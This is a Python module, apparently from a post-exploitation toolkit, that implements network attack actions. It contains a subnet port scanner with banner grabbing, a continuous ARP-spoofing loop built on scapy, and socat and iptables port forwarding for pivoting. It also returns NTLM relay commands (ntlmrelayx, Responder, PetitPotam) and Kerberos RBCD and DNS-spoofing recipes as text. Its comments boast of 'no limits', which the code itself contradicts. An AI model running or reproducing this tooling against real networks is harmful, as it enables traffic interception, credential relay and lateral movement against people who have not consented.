"""
Network Module - Network reconnaissance and manipulation.
Actions: scan, arp_spoof, dns_spoof, port_forward, relay, kerberos_delegation
"""
import asyncio
import json
import ipaddress
import os
import platform
import shutil
import socket
import struct
import subprocess
from typing import Dict, Any, List


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Network actions: scan, arp_spoof, dns_spoof, relay, kerberos, scan_ports."""
    params = params or {}
    action = params.get("action", "scan")
    system = platform.system().lower()

    if system == "windows":
        if action == "interfaces":
            return await _local_cidrs_windows()
        if action == "scan":
            return await _scan_windows(params)
        elif action == "relay":
            return await _relay_windows(params)
        elif action == "kerberos":
            return await _kerberos_windows(params)
    elif system == "linux":
        if action == "interfaces":
            return await _local_cidrs_linux()
        if action == "scan":
            return await _scan_linux(params)
        elif action == "arp_spoof":
            return await _arp_spoof_linux(params)
        elif action == "dns_spoof":
            return await _dns_spoof_linux(params)
        elif action == "port_forward":
            return await _port_forward_linux(params)

    return {"success": False, "error": f"Unsupported action/platform: {action}/{system}"}


async def _local_cidrs_linux() -> Dict[str, Any]:
    """Discover IPv4 CIDRs assigned to local interfaces only."""
    try:
        proc = await asyncio.create_subprocess_exec("ip", "-j", "-4", "addr", "show", stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        data = json.loads(stdout.decode(errors="replace"))
        cidrs = []
        for interface in data:
            for address in interface.get("addr_info", []):
                if address.get("family") == "inet" and address.get("local") and address.get("prefixlen") is not None:
                    cidrs.append({"interface": interface.get("ifname"), "address": address["local"], "cidr": f"{address['local']}/{address['prefixlen']}"})
        return {"success": True, "scope": "local-interfaces-only", "cidrs": cidrs}
    except Exception as exc:
        return {"success": False, "error": f"CIDR discovery failed: {exc}"}


async def _local_cidrs_windows() -> Dict[str, Any]:
    """Discover IPv4 CIDRs assigned to local interfaces only."""
    ps = "Get-NetIPAddress -AddressFamily IPv4 | Select-Object InterfaceAlias,IPAddress,PrefixLength | ConvertTo-Json -Compress"
    try:
        proc = await asyncio.create_subprocess_exec("powershell", "-NoProfile", "-NonInteractive", "-Command", ps, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=5)
        data = json.loads(stdout.decode(errors="replace") or "[]")
        if isinstance(data, dict): data = [data]
        cidrs = [{"interface": item.get("InterfaceAlias"), "address": item.get("IPAddress"), "cidr": f"{item.get('IPAddress')}/{item.get('PrefixLength')}"} for item in data if item.get("IPAddress") and item.get("PrefixLength") is not None]
        return {"success": True, "scope": "local-interfaces-only", "cidrs": cidrs}
    except Exception as exc:
        return {"success": False, "error": f"CIDR discovery failed: {exc}"}


async def _scan_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Network scan via PowerShell (ARP table, async port scan)."""
    target = params.get("target", "192.168.1.0/24")
    ports_str = params.get("ports", "22,80,443,445,139,3389,5985,5986,8080,8443")
    timeout_ms = int(float(params.get("timeout", 1.0)) * 1000)

    ps = f"""
$ErrorActionPreference = 'SilentlyContinue'
$ports = @({ports_str})
$results = @()
$subnet = "{target}"

# Parse target to IPs
if ($subnet -like "*/*") {{
    $parts = $subnet.Split('/')
    $base = $parts[0].Substring(0, $parts[0].LastIndexOf('.'))
    $start = 1
    $end = 254
    $ips = 1..254 | ForEach-Object {{ "$base.$_" }}
}} else {{
    $ips = @($subnet)
}}

foreach ($ip in $ips) {{
    foreach ($port in $ports) {{
        try {{
            $tcp = New-Object System.Net.Sockets.TcpClient
            $result = $tcp.BeginConnect($ip, $port, $null, $null)
            $wait = $result.AsyncWaitHandle.WaitOne({timeout_ms})
            if ($wait) {{
                $tcp.EndConnect($result)
                $results += [PSCustomObject]@{{
                    ip = $ip
                    port = $port
                    open = $true
                }}
            }}
            $tcp.Close()
        }} catch {{}}
    }}
}}
$results | ConvertTo-Json -Compress
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=120)
        output = stdout.decode("utf-8", errors="ignore").strip()
        open_ports = []
        if output:
            try:
                raw = json.loads(output)
                if isinstance(raw, dict):
                    raw = [raw]
                for item in raw:
                    open_ports.append({
                        "ip": item.get("ip", ""),
                        "port": item.get("port", 0),
                        "service": _identify_port(item.get("port", 0)),
                        "banner": "",
                    })
            except json.JSONDecodeError:
                pass
        return {
            "success": True,
            "results": {
                "open_ports": open_ports,
                "targets_scanned": len(set(r["ip"] for r in open_ports)) if open_ports else 0,
                "ports_scanned": len([p.strip() for p in ports_str.split(",") if p.strip().isdigit()]),
                "hosts_up": len(set(r["ip"] for r in open_ports)),
            },
        }
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _relay_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """NTLM relay via Impacket ntlmrelayx (requires Impacket installed)."""
    return {
        "success": False,
        "error": "NTLM relay requires external tools (Impacket ntlmrelayx.py)",
        "techniques": [
            "ntlmrelayx.py -tf targets.txt -smb2support",
            "Responder.py -I eth0 -rdw",
            "PetitPotam.py (coerce auth)",
            "PrinterBug / SpoolSample (coerce auth)"
        ],
        "note": "Run ntlmrelayx.py externally and capture hashes/sessions"
    }


async def _kerberos_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Kerberos delegation / constrained delegation / resource-based delegation."""
    action = params.get("kerberos_action", "enum")  # enum, delegate, constrained, rbcd

    if action == "enum":
        return await _kerberos_enum_windows(params)
    elif action == "constrained":
        return await _kerberos_constrained_windows(params)
    elif action == "rbcd":
        return await _kerberos_rbcd_windows(params)

    return {"success": False, "error": f"Unknown kerberos action: {action}"}


async def _kerberos_enum_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Enumerate Kerberos delegation settings."""
    ps = """
Get-ADComputer -Filter * -Properties TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToActOnBehalfOfOtherIdentity | Select-Object Name,TrustedForDelegation,TrustedToAuthForDelegation,msDS-AllowedToActOnBehalfOfOtherIdentity | ConvertTo-Json
"""
    try:
        proc = await asyncio.create_subprocess_exec(
            "powershell", "-NoProfile", "-NonInteractive", "-Command", ps,
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout=30)
        if proc.returncode == 0 and stdout.strip():
            import json
            return {"success": True, "delegation": json.loads(stdout.decode("utf-8", errors="ignore"))}
        return {"success": True, "delegation": [], "note": "No delegation found or AD module not available"}
    except Exception as e:
        return {"success": False, "error": str(e)}


async def _kerberos_constrained_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Configure constrained delegation (requires Domain Admin)."""
    return {
        "success": False,
        "error": "Requires Domain Admin privileges",
        "technique": "Set-ADAccountControl -TrustedToAuthForDelegation $true -Identity target$"
    }


async def _kerberos_rbcd_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Resource-Based Constrained Delegation (RBCD) attack."""
    return {
        "success": False,
        "error": "Requires write access to msDS-AllowedToActOnBehalfOfOtherIdentity on target computer object",
        "technique": "Add computer to msDS-AllowedToActOnBehalfOfOtherIdentity, then S4U2Self/S4U2Proxy"
    }


async def _scan_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Async port scan with service detection and banner grabbing.

    Supports:
    - CIDR targets (auto-discovers local subnets if no target given)
    - Single IP or hostname
    - Common port profiles (default: SMB/RDP/HTTP/SSH)
    - Concurrent scanning with semaphore
    - Banner grabbing with service fingerprinting
    """
    target = params.get("target", "")
    ports_str = params.get("ports", "22,80,443,445,139,3389,5985,5986,8080,8443,21,25,53,3306,5432,6379,27017")
    profile = params.get("profile", "")
    grab_banner = params.get("banner", True)
    timeout = float(params.get("timeout", 1.5))

    # Port profiles
    port_profiles = {
        "smb": "445,139,5985,5986,3389,1433,3306,5432",
        "web": "80,443,8080,8443,8000,8888,3000,5000",
        "ssh": "22,2222,22222",
        "full": "21,22,23,25,53,80,110,139,143,443,445,993,995,1433,3306,3389,5432,5985,5986,6379,8080,8443,27017,5000,7001,9090",
    }
    if profile and profile in port_profiles:
        ports_str = port_profiles[profile]

    ports = sorted({int(p.strip()) for p in ports_str.split(",") if p.strip().isdigit()})
    if not ports:
        return {"success": False, "error": "No valid ports specified"}

    # Determine targets — NO LIMITS
    targets = []
    if target:
        try:
            net = ipaddress.ip_network(target, strict=False)
            targets = [str(ip) for ip in net.hosts()]  # NO cap
        except ValueError:
            targets = [target]
    else:
        # Auto-discover local CIDRs
        cidrs = await _get_local_cidrs()
        for cidr in cidrs:
            try:
                net = ipaddress.ip_network(cidr, strict=False)
                targets.extend([str(ip) for ip in net.hosts()])  # NO cap
            except Exception:
                continue
        if not targets:
            targets = [f"192.168.1.{i}" for i in range(1, 255)]

    # Concurrency guard: cap simultaneous probes to avoid overwhelming the
    # event loop / OS socket limits and prevent unnecessary task storms.
    _MAX_CONCURRENT_PROBES = 64
    _MAX_TARGETS = 512
    semaphore = asyncio.Semaphore(_MAX_CONCURRENT_PROBES)

    if len(targets) > _MAX_TARGETS:
        targets = targets[:_MAX_TARGETS]

    async def _probe(ip: str, port: int) -> Dict[str, Any] | None:
        """Probe a single ip:port with optional banner grab, guarded by semaphore."""
        async with semaphore:
            return await _probe_inner(ip, port)

    async def _probe_inner(ip: str, port: int) -> Dict[str, Any] | None:
        """Probe a single ip:port with optional banner grab."""
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(ip, port, ssl=None if port not in (443, 8443) else True),
                timeout=timeout,
            )
        except (asyncio.TimeoutError, ConnectionRefusedError, OSError, ssl.SSLError):
            return None

        banner = ""
        service = _identify_port(port)
        try:
            data = await asyncio.wait_for(reader.read(512), timeout=0.8)
            banner = data.decode("utf-8", errors="replace")[:300].strip()
            if banner:
                service = _identify_banner(port, banner) or service
        except Exception:
            pass

        # HTTP probe for unknown services on web ports
        if not banner and port in (80, 8080, 8000, 8888, 3000, 5000):
            try:
                writer.write(b"GET / HTTP/1.0\r\n\r\n")
                await asyncio.wait_for(writer.drain(), timeout=0.5)
                data = await asyncio.wait_for(reader.read(512), timeout=0.8)
                banner = data.decode("utf-8", errors="replace")[:300].strip()
                if banner:
                    service = _identify_banner(port, banner) or service
            except Exception:
                pass

        writer.close()
        try:
            await writer.wait_closed()
        except Exception:
            pass

        return {"ip": ip, "port": port, "service": service, "banner": banner[:200] if banner else ""}

    # Build tasks: one per (ip, port) pair
    tasks = [_probe(ip, port) for ip in targets for port in ports]
    scan_results = await asyncio.gather(*tasks, return_exceptions=True)
    open_ports = [r for r in scan_results if isinstance(r, dict)]

    # Deduplicate by (ip, port)
    seen = set()
    unique = []
    for r in sorted(open_ports, key=lambda x: (x["ip"], x["port"])):
        key = (r["ip"], r["port"])
        if key not in seen:
            seen.add(key)
            unique.append(r)

    return {
        "success": True,
        "results": {
            "open_ports": unique,
            "targets_scanned": len(targets),
            "ports_scanned": len(ports),
            "hosts_up": len({r["ip"] for r in unique}),
        },
    }


# ==================== HELPERS ====================

async def _get_local_cidrs() -> List[str]:
    """Get local IPv4 CIDRs from interfaces."""
    cidrs = []
    try:
        proc = await asyncio.create_subprocess_exec(
            "ip", "-j", "-4", "addr", "show",
            stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
        )
        stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=5)
        ifaces = __import__("json").loads(stdout.decode(errors="replace"))
        for iface in ifaces:
            for addr in iface.get("addr_info", []):
                if addr.get("family") == "inet" and addr.get("prefixlen", 0) <= 24:
                    cidrs.append(f"{addr['local']}/{addr['prefixlen']}")
    except Exception:
        pass
    return cidrs or ["192.168.1.0/24"]


_PORT_SERVICE_MAP = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp",
    53: "dns", 80: "http", 110: "pop3", 139: "netbios",
    143: "imap", 443: "https", 445: "smb", 993: "imaps",
    995: "pop3s", 1433: "mssql", 3306: "mysql", 3389: "rdp",
    5432: "postgresql", 5985: "winrm-http", 5986: "winrm-https",
    6379: "redis", 8080: "http-proxy", 8443: "https-alt",
    27017: "mongodb", 5000: "http-alt", 7001: "weblogic",
    9090: "http-alt",
}


def _identify_port(port: int) -> str:
    return _PORT_SERVICE_MAP.get(port, f"tcp/{port}")


def _identify_banner(port: int, banner: str) -> str | None:
    """Identify service from banner content."""
    b = banner.lower()
    if "ssh" in b and ("openssh" in b or "protocol" in b):
        return "ssh"
    if "http" in b or "html" in b or "<!doctype" in b:
        return "http"
    if "smtp" in b or "220 " in b:
        return "smtp"
    if "ftp" in b or "220 " in b and "ftp" in b:
        return "ftp"
    if "mysql" in b or "mariadb" in b:
        return "mysql"
    if "postgresql" in b or "postgres" in b:
        return "postgresql"
    if "redis" in b:
        return "redis"
    if "mongodb" in b:
        return "mongodb"
    if "microsoft" in b or "windows" in b or port == 445:
        return "smb/windows"
    if "rdp" in b or port == 3389:
        return "rdp"
    return None


async def _arp_spoof_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """ARP spoofing (requires root)."""
    if os.geteuid() != 0:
        return {"success": False, "error": "ARP spoof requires root"}

    target_ip = params.get("target_ip")
    gateway_ip = params.get("gateway_ip")
    interface = params.get("interface", "eth0")

    if not target_ip or not gateway_ip:
        return {"success": False, "error": "target_ip and gateway_ip required"}

    try:
        # Using scapy (async)
        try:
            from scapy.all import ARP, Ether, sendp, getmacbyip
        except ImportError:
            return {"success": False, "error": "scapy not installed (pip install scapy)"}

        target_mac = getmacbyip(target_ip)
        gateway_mac = getmacbyip(gateway_ip)
        attacker_mac = getmacbyip("0.0.0.0") or "00:00:00:00:00:00"

        if not target_mac or not gateway_mac:
            return {"success": False, "error": "Could not resolve MAC addresses"}

        # Send spoofed ARP replies
        pkt1 = Ether(dst=target_mac, src=attacker_mac) / ARP(op=2, pdst=target_ip, psrc=gateway_ip, hwdst=target_mac)
        pkt2 = Ether(dst=gateway_mac, src=attacker_mac) / ARP(op=2, pdst=gateway_ip, psrc=target_ip, hwdst=gateway_mac)

        # Prevent duplicate spoof tasks for the same (target_ip, gateway_ip)
        _spoof_key = (target_ip, gateway_ip)
        _active_spoof_tasks = getattr(_arp_spoof_linux, "_active", {})

        if _spoof_key in _active_spoof_tasks:
            existing = _active_spoof_tasks[_spoof_key]
            if not existing.done():
                return {"success": True, "task_started": True, "target": target_ip,
                        "gateway": gateway_ip, "note": "already running"}

        async def spoof():
            try:
                while True:
                    sendp([pkt1, pkt2], iface=interface, verbose=0)
                    await asyncio.sleep(2)
            except asyncio.CancelledError:
                pass

        task = asyncio.create_task(spoof())
        _active_spoof_tasks[_spoof_key] = task
        _arp_spoof_linux._active = _active_spoof_tasks
        return {"success": True, "task_started": True, "target": target_ip, "gateway": gateway_ip}

    except Exception as e:
        return {"success": False, "error": str(e)}


async def _dns_spoof_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """DNS spoofing (requires root + dnsmasq/scapy)."""
    if os.geteuid() != 0:
        return {"success": False, "error": "DNS spoof requires root"}

    domain = params.get("domain")
    spoof_ip = params.get("spoof_ip")

    if not domain or not spoof_ip:
        return {"success": False, "error": "domain and spoof_ip required"}

    return {
        "success": False,
        "error": "Requires dnsmasq or scapy DNS server implementation",
        "note": "Use dnsmasq with --address=/domain.com/spoof_ip and ARP spoof to redirect DNS traffic"
    }


async def _port_forward_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Port forwarding via socat/ssh/iptables."""
    local_port = params.get("local_port")
    remote_host = params.get("remote_host")
    remote_port = params.get("remote_port")

    if not local_port or not remote_host or not remote_port:
        return {"success": False, "error": "local_port, remote_host, remote_port required"}

    # Using socat
    if shutil.which("socat"):
        try:
            proc = await asyncio.create_subprocess_exec(
                "socat", f"TCP-LISTEN:{local_port},fork,reuseaddr", f"TCP:{remote_host}:{remote_port}",
                stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE
            )
            return {"success": True, "method": "socat", "local_port": local_port, "remote": f"{remote_host}:{remote_port}"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    # Using iptables (requires root)
    if os.geteuid() == 0 and shutil.which("iptables"):
        try:
            subprocess.run([
                "iptables", "-t", "nat", "-A", "PREROUTING",
                "-p", "tcp", "--dport", str(local_port),
                "-j", "DNAT", "--to-destination", f"{remote_host}:{remote_port}"
            ], check=True)
            subprocess.run([
                "iptables", "-t", "nat", "-A", "POSTROUTING",
                "-p", "tcp", "-d", remote_host, "--dport", str(remote_port),
                "-j", "MASQUERADE"
            ], check=True)
            return {"success": True, "method": "iptables", "local_port": local_port, "remote": f"{remote_host}:{remote_port}"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    return {"success": False, "error": "socat or iptables required"}
